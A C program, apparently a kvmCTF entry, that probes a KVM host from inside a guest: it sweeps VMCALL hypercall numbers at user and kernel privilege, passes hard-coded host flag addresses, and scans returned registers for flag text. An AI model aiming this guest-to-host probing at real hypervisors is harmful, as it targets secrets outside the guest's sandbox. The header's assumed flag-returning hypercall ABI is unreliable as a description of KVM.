/*
 * flaghunt.c - kvmCTF hypercall-ABI hail-mary v2 (2026-11-30)
 *
 * Basis (verified facts this builds on):
 *   - VMCALL from guest userspace IS intercepted and handled by the host:
 *     rax=100 -> rax=0xffffffffffffffff with zeros AND with the flag addrs
 *     in rbx/rcx (hypercall100.c, 0200Z slot). rax=0 probe also -> -1.
 *   - /root/addresses intel (host-provided): hypercall ABI = VMCALL rax=100,
 *     -1 = flag-check failure, flag returns in RAX on success.
 *     write_flag VA 0xffffffff82820c60 (PA 0x5e20c60),
 *     read_flag  VA 0xffffffff82d817a0 (PA 0x63817a0).
 *   - Static vmlinux holds placeholder 0xdeadbeef41424344 at write_flag;
 *     the running host materializes the real flag there.
 *
 * THE decisive experiment Phase A runs: a plain unknown KVM PV number
 * (e.g. 0x7fffffff) returns -KVM_ENOSYS (-38 = 0xffffffffffffffda) under
 * stock KVM. Every prior probe returned -1. If unknown numbers return
 * something OTHER than -1, then -1 at nr=100 is a DELIBERATE, special
 * handler answer -> the documented ABI is real and we learn the argument
 * contract. If unknowns also return -1, the host patched a catch-all and
 * the number sweep hunts for the number that is NOT -1 (read-flag path,
 * $50k tier, needs no corruption at all).
 *
 * Phase A (CPL3, guest userspace VMCALL, full reg capture):
 *   A0 control probes (unknown nr baseline)
 *   A1 nr sweep 0..4095 in two arg contexts (zeros; flag addrs in rbx/rcx)
 *      - prints ONLY deviations from baseline, plus counts
 *   A2 nr=100 argument-permutation matrix (VA/PA/placeholder/value in
 *      rbx/rcx/rdx/rsi/rdi/r8-r11), ALL results printed
 *   A3 neighbor sweep nr=96..104 (off-by-one handler variants)
 *   FLAGSHAPED detector: any returned register whose 8 bytes are printable
 *   ASCII is shouted out; placeholder 0xdeadbeef41424344 leaking back is
 *   shouted out (proves the handler reads write_flag).
 *
 * Phase B (CPL0, inside a minimal real-mode L1 vCPU via /dev/kvm):
 *   Same probes executed at CPL0 with args set via KVM_SET_REGS and results
 *   read via KVM_GET_REGS (captures r8-r15 too). If the handler is
 *   CPL-gated, this is the context that answers differently. If the
 *   VMCALL is punted to userspace instead (KVM_EXIT_HYPERCALL), we record
 *   kvm_run.hypercall.nr/args/ret - itself a finding about the handler's
 *   gating. VM creation failure is reported, not fatal.
 *
 * Build (in guest, as root):  gcc -O2 -o flaghunt flaghunt.c
 * Run:                       ./flaghunt | tee flaghunt.log
 * UAPI structs embedded verbatim from v6.18.y headers (same lineage as
 * kvmfuzz.c, ABI-verified via Actions run 46357057481).
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <signal.h>
#include <setjmp.h>

/* ---------------- flag intel (see header comment) ---------------- */

static const uint64_t W_VA   = 0xffffffff82820c60ULL; /* write flag */
static const uint64_t R_VA   = 0xffffffff82d817a0ULL; /* read flag  */
static const uint64_t W_PA   = 0x5e20c60ULL;
static const uint64_t R_PA   = 0x63817a0ULL;
static const uint64_t PLACEHOLDER = 0xdeadbeef41424344ULL;

/* ---------------- UAPI (v6.18.y, verbatim subset) ---------------- */

#define KVMIO 0xAE
#define KVM_API_VERSION 12
#define KVM_GET_API_VERSION      _IO(KVMIO, 0x00)
#define KVM_CREATE_VM            _IO(KVMIO, 0x01)
#define KVM_GET_VCPU_MMAP_SIZE   _IO(KVMIO, 0x04)
#define KVM_CREATE_VCPU          _IO(KVMIO, 0x41)
#define KVM_SET_USER_MEMORY_REGION _IOW(KVMIO, 0x46, struct kvm_userspace_memory_region)
#define KVM_RUN                 _IO(KVMIO, 0x80)
#define KVM_GET_REGS            _IOR(KVMIO, 0x81, struct kvm_regs)
#define KVM_SET_REGS            _IOW(KVMIO, 0x82, struct kvm_regs)
#define KVM_GET_SREGS           _IOR(KVMIO, 0x83, struct kvm_sregs)
#define KVM_SET_SREGS           _IOW(KVMIO, 0x84, struct kvm_sregs)

struct kvm_regs {
	uint64_t rax, rbx, rcx, rdx;
	uint64_t rsi, rdi, rsp, rbp;
	uint64_t r8, r9, r10, r11;
	uint64_t r12, r13, r14, r15;
	uint64_t rip, rflags;
};

struct kvm_segment {
	uint64_t base;
	uint32_t limit;
	uint16_t selector;
	uint8_t type;
	uint8_t present, dpl, db, s, l, g, avl;
	uint8_t unusable;
	uint8_t padding;
};

struct kvm_dtable {
	uint64_t base;
	uint16_t limit;
	uint16_t padding[3];
};

struct kvm_sregs {
	struct kvm_segment cs, ds, es, fs, gs, ss;
	struct kvm_segment tr, ldt;
	struct kvm_dtable gdt, idt;
	uint64_t cr0, cr2, cr3, cr4;
	uint64_t cr8;
	uint64_t efer;
	uint64_t apic_base;
	uint64_t interrupt_bitmap[(256 + 63) / 64];
};

struct kvm_userspace_memory_region {
	uint32_t slot;
	uint32_t flags;
	uint64_t guest_phys_addr;
	uint64_t memory_size;
	uint64_t userspace_addr;
};

/* x86 kvm_run prefix, exact 6.18.y layout (no __KVM_S390 on x86):
 *   0:u8 request_interrupt_window  1:u8 immediate_exit  2..7: pad
 *   8:u32 exit_reason               12:u8 ready  13:u8 if_flag  14:u16 flags
 *  16:u64 cr8   24:u64 apic_base   32: union {
 *     hypercall: 32:u64 nr, 40:u64 args[6], 88:u64 ret, 96:u64 flags } */
struct kvm_run_x86 {
	uint8_t request_interrupt_window;
	uint8_t immediate_exit;
	uint8_t padding1[6];
	uint32_t exit_reason;
	uint8_t ready_for_interrupt_injection;
	uint8_t if_flag;
	uint16_t flags;
	uint64_t cr8;
	uint64_t apic_base;
	/* union overlay (only hypercall decoded) */
	uint64_t hc_nr;
	uint64_t hc_args[6];
	uint64_t hc_ret;
	uint64_t hc_flags;
};

#define KVM_EXIT_UNKNOWN      0
#define KVM_EXIT_EXCEPTION    1
#define KVM_EXIT_IO          2
#define KVM_EXIT_HYPERCALL   3
#define KVM_EXIT_DEBUG       4
#define KVM_EXIT_HLT         5
#define KVM_EXIT_MMIO        6
#define KVM_EXIT_SHUTDOWN    8
#define KVM_EXIT_FAIL_ENTRY  9
#define KVM_EXIT_INTR        10
#define KVM_EXIT_INTERNAL_ERROR 17
#define KVM_EXIT_SYSTEM_EVENT 24

/* ---------------- arg block ---------------- */

struct hc {
	uint64_t rax, rbx, rcx, rdx, rsi, rdi, r8, r9, r10, r11;
};

static const char *exit_name(uint32_t r)
{
	switch (r) {
	case KVM_EXIT_UNKNOWN: return "UNKNOWN";
	case KVM_EXIT_EXCEPTION: return "EXCEPTION";
	case KVM_EXIT_IO: return "IO";
	case KVM_EXIT_HYPERCALL: return "HYPERCALL";
	case KVM_EXIT_DEBUG: return "DEBUG";
	case KVM_EXIT_HLT: return "HLT";
	case KVM_EXIT_MMIO: return "MMIO";
	case KVM_EXIT_SHUTDOWN: return "SHUTDOWN";
	case KVM_EXIT_FAIL_ENTRY: return "FAIL_ENTRY";
	case KVM_EXIT_INTR: return "INTR";
	case KVM_EXIT_INTERNAL_ERROR: return "INTERNAL_ERROR";
	case KVM_EXIT_SYSTEM_EVENT: return "SYSTEM_EVENT";
	default: return "?";
	}
}

static int printable8(uint64_t v)
{
	for (int i = 0; i < 8; i++) {
		uint8_t b = (v >> (i * 8)) & 0xff;
		if (b < 0x20 || b > 0x7e)
			return 0;
	}
	return 1;
}

/* shout if any returned reg looks like flag material */
static void shout(const char *ctx, const struct hc *o)
{
	const uint64_t *v = (const uint64_t *)o;
	static const char *nm[11] = { "rax","rbx","rcx","rdx","rsi","rdi",
				      "r8","r9","r10","r11", NULL };
	for (int i = 0; i < 10; i++) {
		if (v[i] == PLACEHOLDER)
			printf("[!!!] %s: reg %s returned the PLACEHOLDER "
			       "0xdeadbeef41424344 - handler READ write_flag\n",
			       ctx, nm[i]);
		if (printable8(v[i]))
			printf("[!!!] %s: FLAGSHAPED reg %s = 0x%016llx "
			       "(%c%c%c%c%c%c%c%c)\n", ctx, nm[i],
			       (unsigned long long)v[i],
			       (int)((v[i] >> 0) & 0xff), (int)((v[i] >> 8) & 0xff),
			       (int)((v[i] >> 16) & 0xff), (int)((v[i] >> 24) & 0xff),
			       (int)((v[i] >> 32) & 0xff), (int)((v[i] >> 40) & 0xff),
			       (int)((v[i] >> 48) & 0xff), (int)((v[i] >> 56) & 0xff));
	}
}

/* ---------------- Phase A: CPL3 userspace VMCALL ---------------- */

static jmp_buf ill_jmp;
static volatile sig_atomic_t ill_hit;

static void on_ill(int sig)
{
	(void)sig;
	ill_hit = 1;
	siglongjmp(ill_jmp, 1);
}

static void vmcall_userspace(struct hc *io)
{
	register uint64_t r8 asm("r8") = io->r8;
	register uint64_t r9 asm("r9") = io->r9;
	register uint64_t r10 asm("r10") = io->r10;
	register uint64_t r11 asm("r11") = io->r11;

	asm volatile("vmcall"
		     : "+a"(io->rax), "+b"(io->rbx), "+c"(io->rcx),
		       "+d"(io->rdx), "+S"(io->rsi), "+D"(io->rdi),
		       "+r"(r8), "+r"(r9), "+r"(r10), "+r"(r11)
		     :
		     : "memory", "cc");
	io->r8 = r8; io->r9 = r9; io->r10 = r10; io->r11 = r11;
}

static struct hc hc_probe(uint64_t nr, uint64_t rbx, uint64_t rcx, uint64_t rdx,
			  uint64_t rsi, uint64_t rdi)
{
	struct hc io = { nr, rbx, rcx, rdx, rsi, rdi, 0, 0, 0, 0 };
	vmcall_userspace(&io);
	return io;
}

static void phase_a(void)
{
	struct hc c;
	uint64_t ctl0 = 0xdeadbeefdeadbeefULL, ctlA = 0xdeadbeefdeadbeefULL;
	int dev0 = 0, devA = 0;
	unsigned long n0 = 0, nA = 0;

	printf("=== PHASE A: userspace VMCALL (CPL3) ===\n");

	/* A0: controls - the decisive baseline */
	c = hc_probe(0x7fffffffULL, 0, 0, 0, 0, 0);
	printf("[A0] nr=0x7fffffff (unknown) -> rax=0x%016llx\n",
	       (unsigned long long)c.rax);
	ctl0 = c.rax;
	c = hc_probe(0xffffffffffff1234ULL, 0, 0, 0, 0, 0);
	printf("[A0] nr=0xffffffffffff1234 (unknown) -> rax=0x%016llx\n",
	       (unsigned long long)c.rax);
	if (c.rax != ctl0)
		printf("[!] two unknowns differ: baseline not stable\n");

	c = hc_probe(100, 0, 0, 0, 0, 0);
	printf("[A0] nr=100 zeros -> rax=0x%016llx\n",
	       (unsigned long long)c.rax);
	c = hc_probe(0, 0, 0, 0, 0, 0);
	printf("[A0] nr=0 -> rax=0x%016llx\n", (unsigned long long)c.rax);
	printf("[!] DECISIVE: unknown baseline=0x%016llx vs nr100=... above: "
	       "if DIFFERENT, nr=100 is a real special handler; if SAME, "
	       "sweep below finds what is special.\n",
	       (unsigned long long)ctl0);

	/* A1: nr sweep in two arg contexts */
	for (uint64_t nr = 0; nr < 4096; nr++) {
		c = hc_probe(nr, 0, 0, 0, 0, 0);
		if (c.rax != ctl0) {
			printf("[A1] ctx0 nr=%lu -> rax=0x%016llx  [DEVIATION]\n",
			       (unsigned long)nr, (unsigned long long)c.rax);
			dev0++;
			shout("A1-ctx0", &c);
		} else {
			n0++;
		}
	}
	/* ctxA control: same unknown number, but with the flag addrs set,
	 * so the second sweep is measured against its own arg-context. */
	c = hc_probe(0x7fffffffULL, W_VA, R_VA, 0, 0, 0);
	ctlA = c.rax;
	printf("[A1] ctxA control nr=0x7fffffff (rbx=W_VA rcx=R_VA) -> "
	       "rax=0x%016llx\n", (unsigned long long)ctlA);
	for (uint64_t nr = 0; nr < 4096; nr++) {
		c = hc_probe(nr, W_VA, R_VA, 0, 0, 0);
		if (c.rax != ctlA) {
			printf("[A1] ctxA nr=%lu (rbx=W_VA rcx=R_VA) -> "
			       "rax=0x%016llx  [DEVIATION]\n",
			       (unsigned long)nr, (unsigned long long)c.rax);
			devA++;
			shout("A1-ctxA", &c);
		} else {
			nA++;
		}
	}
	printf("[A1] sweep done: ctx0 %lu baseline / %d deviations; "
	       "ctxA %lu baseline / %d deviations\n",
	       n0, dev0, nA, devA);

	/* A2: nr=100 permutation matrix, all printed */
	printf("[A2] nr=100 matrix (rbx,rcx,rdx):\n");
	{
		const uint64_t vals[7] = { 0, W_VA, R_VA, W_PA, R_PA,
					   PLACEHOLDER, 1 };
		const uint64_t dxs[3] = { 0, 1, W_VA };
		for (int i = 0; i < 7; i++) {
			for (int j = 0; j < 7; j++) {
				for (int k = 0; k < 3; k++) {
					c = hc_probe(100, vals[i], vals[j],
						     dxs[k], 0, 0);
					printf("[A2] rbx=0x%016llx rcx=0x%016llx "
					       "rdx=0x%016llx -> rax=0x%016llx\n",
					       (unsigned long long)vals[i],
					       (unsigned long long)vals[j],
					       (unsigned long long)dxs[k],
					       (unsigned long long)c.rax);
					shout("A2", &c);
				}
			}
		}
	}

	/* A2b: other arg registers carrying the addrs */
	c = hc_probe(100, 0, 0, 0, W_VA, R_VA);
	printf("[A2b] rsi=W_VA rdi=R_VA -> rax=0x%016llx\n",
	       (unsigned long long)c.rax);
	shout("A2b", &c);
	{
		struct hc io = { 100, 0, 0, 0, 0, 0, W_VA, R_VA, W_PA, R_PA };
		vmcall_userspace(&io);
		printf("[A2b] r8=W_VA r9=R_VA r10=W_PA r11=R_PA -> "
		       "rax=0x%016llx rbx=0x%016llx rcx=0x%016llx\n",
		       (unsigned long long)io.rax, (unsigned long long)io.rbx,
		       (unsigned long long)io.rcx);
		shout("A2b-regs", &io);
	}

	/* A3: neighbor numbers with and without addrs */
	for (uint64_t nr = 96; nr <= 104; nr++) {
		c = hc_probe(nr, W_VA, R_VA, 0, 0, 0);
		printf("[A3] nr=%lu (rbx=W_VA rcx=R_VA) -> rax=0x%016llx\n",
		       (unsigned long)nr, (unsigned long long)c.rax);
		shout("A3", &c);
	}

	printf("=== PHASE A COMPLETE ===\n");
}

/* ---------------- Phase B: CPL0 inside minimal real-mode L1 ---------------- */

static int g_kvm_fd = -1, g_vm_fd = -1, g_vcpu_fd = -1;
static struct kvm_run_x86 *g_run;
static uint8_t *g_ram;
static jmp_buf run_jmp;
static volatile sig_atomic_t run_tmo;

static void on_alarm(int sig)
{
	(void)sig;
	run_tmo = 1;
	siglongjmp(run_jmp, 1);
}

static void seg_set(struct kvm_segment *s, int code)
{
	memset(s, 0, sizeof(*s));
	s->base = 0;
	s->limit = 0xffff;
	s->selector = 0;
	s->type = code ? 11 : 3;
	s->present = 1;
	s->dpl = 0;
	s->db = 0;
	s->s = 1;
}

static int phase_b_init(void)
{
	struct kvm_userspace_memory_region region;
	struct kvm_sregs sr;
	int mmap_sz;

	g_kvm_fd = open("/dev/kvm", O_RDWR);
	if (g_kvm_fd < 0) {
		printf("[B] open /dev/kvm: %s\n", strerror(errno));
		return -1;
	}
	printf("[B] KVM_GET_API_VERSION -> %d (expect %d)\n",
	       ioctl(g_kvm_fd, KVM_GET_API_VERSION), KVM_API_VERSION);
	mmap_sz = ioctl(g_kvm_fd, KVM_GET_VCPU_MMAP_SIZE);
	if (mmap_sz <= 0) {
		printf("[B] GET_VCPU_MMAP_SIZE: %s\n", strerror(errno));
		return -1;
	}
	g_vm_fd = ioctl(g_kvm_fd, KVM_CREATE_VM, 0);
	if (g_vm_fd < 0) {
		printf("[B] KVM_CREATE_VM: %s (VM creation unavailable; "
		       "Phase B skipped)\n", strerror(errno));
		return -1;
	}
	g_ram = mmap(NULL, 0x3000, PROT_READ | PROT_WRITE,
		     MAP_SHARED | MAP_ANONYMOUS, -1, 0);
	if (g_ram == MAP_FAILED) {
		printf("[B] ram mmap: %s\n", strerror(errno));
		return -1;
	}
	/* GPA 0x1000..0x3fff == g_ram[0..0x2fff] */
	memset(&region, 0, sizeof(region));
	region.slot = 0;
	region.guest_phys_addr = 0x1000;
	region.memory_size = 0x3000;
	region.userspace_addr = (uint64_t)(uintptr_t)g_ram;
	if (ioctl(g_vm_fd, KVM_SET_USER_MEMORY_REGION, &region) < 0) {
		printf("[B] SET_USER_MEMORY_REGION: %s\n", strerror(errno));
		return -1;
	}
	g_vcpu_fd = ioctl(g_vm_fd, KVM_CREATE_VCPU, 0);
	if (g_vcpu_fd < 0) {
		printf("[B] KVM_CREATE_VCPU: %s\n", strerror(errno));
		return -1;
	}
	g_run = mmap(NULL, (size_t)mmap_sz, PROT_READ | PROT_WRITE,
		     MAP_SHARED, g_vcpu_fd, 0);
	if (g_run == MAP_FAILED) {
		printf("[B] kvm_run mmap: %s\n", strerror(errno));
		return -1;
	}

	/* real-mode sregs */
	memset(&sr, 0, sizeof(sr));
	seg_set(&sr.cs, 1);
	seg_set(&sr.ds, 0); seg_set(&sr.es, 0); seg_set(&sr.fs, 0);
	seg_set(&sr.gs, 0); seg_set(&sr.ss, 0);
	sr.tr.unusable = 1; sr.ldt.unusable = 1;
	sr.gdt.base = 0; sr.gdt.limit = 0;
	sr.idt.base = 0; sr.idt.limit = 0;
	sr.cr0 = 0x10;          /* ET only: real mode, PE=0 */
	sr.cr4 = 0;
	sr.efer = 0;
	sr.apic_base = 0xfee00000;
	if (ioctl(g_vcpu_fd, KVM_SET_SREGS, &sr) < 0) {
		printf("[B] KVM_SET_SREGS: %s\n", strerror(errno));
		return -1;
	}

	/* code page at GPA 0x1000 == g_ram[0]: vmcall (0f 01 c1); hlt (f4) */
	g_ram[0] = 0x0f; g_ram[1] = 0x01; g_ram[2] = 0xc1; g_ram[3] = 0xf4;
	return 0;
}

static void b_run(uint64_t nr, uint64_t rbx, uint64_t rcx, uint64_t rdx,
		  uint64_t rsi, uint64_t rdi, uint64_t r8, uint64_t r9,
		  uint64_t r10, uint64_t r11)
{
	struct kvm_regs r;
	int ret;

	memset(&r, 0, sizeof(r));
	r.rax = nr; r.rbx = rbx; r.rcx = rcx; r.rdx = rdx;
	r.rsi = rsi; r.rdi = rdi; r.r8 = r8; r.r9 = r9;
	r.r10 = r10; r.r11 = r11;
	r.rip = 0x1000; r.rsp = 0x3800; r.rflags = 0x2;
	if (ioctl(g_vcpu_fd, KVM_SET_REGS, &r) < 0) {
		printf("[B] SET_REGS: %s\n", strerror(errno));
		return;
	}

	run_tmo = 0;
	alarm(3);
	if (sigsetjmp(run_jmp, 1) == 0) {
		ret = ioctl(g_vcpu_fd, KVM_RUN, NULL);
		alarm(0);
		if (ret < 0) {
			printf("[B] nr=0x%016llx KVM_RUN: %s\n",
			       (unsigned long long)nr, strerror(errno));
			return;
		}
	} else {
		alarm(0);
		printf("[B] nr=0x%016llx KVM_RUN TIMEOUT\n",
		       (unsigned long long)nr);
		return;
	}

	if (ioctl(g_vcpu_fd, KVM_GET_REGS, &r) < 0) {
		printf("[B] GET_REGS: %s\n", strerror(errno));
		return;
	}
	printf("[B] nr=0x%016llx rbx=0x%016llx rcx=0x%016llx -> "
	       "exit=%s(%u) rip=0x%llx rax=0x%016llx rdx=0x%016llx "
	       "r8=0x%016llx r9=0x%016llx\n",
	       (unsigned long long)nr, (unsigned long long)rbx,
	       (unsigned long long)rcx, exit_name(g_run->exit_reason),
	       g_run->exit_reason, (unsigned long long)r.rip,
	       (unsigned long long)r.rax, (unsigned long long)r.rdx,
	       (unsigned long long)r.r8, (unsigned long long)r.r9);
	if (g_run->exit_reason == KVM_EXIT_HYPERCALL) {
		printf("[B]   punted hypercall: nr=0x%016llx ret=0x%016llx "
		       "flags=0x%016llx args=%016llx %016llx %016llx\n",
		       (unsigned long long)g_run->hc_nr,
		       (unsigned long long)g_run->hc_ret,
		       (unsigned long long)g_run->hc_flags,
		       (unsigned long long)g_run->hc_args[0],
		       (unsigned long long)g_run->hc_args[1],
		       (unsigned long long)g_run->hc_args[2]);
	}
	{
		struct hc o = { r.rax, r.rbx, r.rcx, r.rdx, r.rsi, r.rdi,
				r.r8, r.r9, r.r10, r.r11 };
		shout("B", &o);
	}
}

static void phase_b(void)
{
	printf("=== PHASE B: CPL0 VMCALL inside minimal real-mode L1 ===\n");
	if (phase_b_init() < 0) {
		printf("[B] init failed; Phase B skipped\n");
		return;
	}
	signal(SIGALRM, on_alarm);

	/* controls + neighbors + matrix + small sweep */
	b_run(0x7fffffffULL, 0, 0, 0, 0, 0, 0, 0, 0, 0);
	b_run(100, 0, 0, 0, 0, 0, 0, 0, 0, 0);
	b_run(100, W_VA, R_VA, 0, 0, 0, 0, 0, 0, 0);
	b_run(100, R_VA, W_VA, 0, 0, 0, 0, 0, 0, 0);
	b_run(100, W_PA, R_PA, 0, 0, 0, 0, 0, 0, 0);
	b_run(100, PLACEHOLDER, PLACEHOLDER, 0, 0, 0, 0, 0, 0, 0);
	b_run(100, 0, 0, 0, W_VA, R_VA, W_VA, R_VA, W_PA, R_PA);
	b_run(0, 0, 0, 0, 0, 0, 0, 0, 0, 0);
	for (uint64_t nr = 96; nr <= 104; nr++)
		b_run(nr, W_VA, R_VA, 0, 0, 0, 0, 0, 0, 0);
	for (uint64_t nr = 0; nr < 256; nr++)
		b_run(nr, W_VA, R_VA, 0, 0, 0, 0, 0, 0, 0);
	printf("=== PHASE B COMPLETE ===\n");
}

/* ---------------- main ---------------- */

int main(void)
{
	char buf[4096];
	FILE *f;

	setvbuf(stdout, NULL, _IOLBF, 0);

	printf("flaghunt v2 - kvmCTF hypercall-ABI hail-mary\n");
	printf("W_VA=0x%016llx R_VA=0x%016llx W_PA=0x%llx R_PA=0x%llx\n",
	       (unsigned long long)W_VA, (unsigned long long)R_VA,
	       (unsigned long long)W_PA, (unsigned long long)R_PA);

	/* Phase 0: fresh per-boot intel */
	f = fopen("/root/addresses", "r");
	if (f) {
		printf("=== PHASE 0: /root/addresses (fresh this boot) ===\n");
		while (fgets(buf, sizeof(buf), f))
			printf("[addr] %s", buf);
		fclose(f);
	} else {
		printf("[addr] /root/addresses not readable: %s\n",
		       strerror(errno));
	}

	/* Phase A, guarded: VMCALL must never #UD inside a KVM guest, but if
	 * this binary somehow runs outside a VM, skip instead of dying. */
	signal(SIGILL, on_ill);
	signal(SIGSEGV, on_ill);
	if (sigsetjmp(ill_jmp, 1) == 0) {
		phase_a();
	} else {
		printf("[A] SIGILL/SIGSEGV on VMCALL (%d) - not inside a VM? "
		       "Phase A aborted\n", (int)ill_hit);
	}
	signal(SIGILL, SIG_DFL);
	signal(SIGSEGV, SIG_DFL);

	phase_b();

	printf("flaghunt done. Grep the log for '!!!' (flag-shaped or "
	       "placeholder hits) and 'DEVIATION' (non-baseline returns).\n");
	return 0;
}
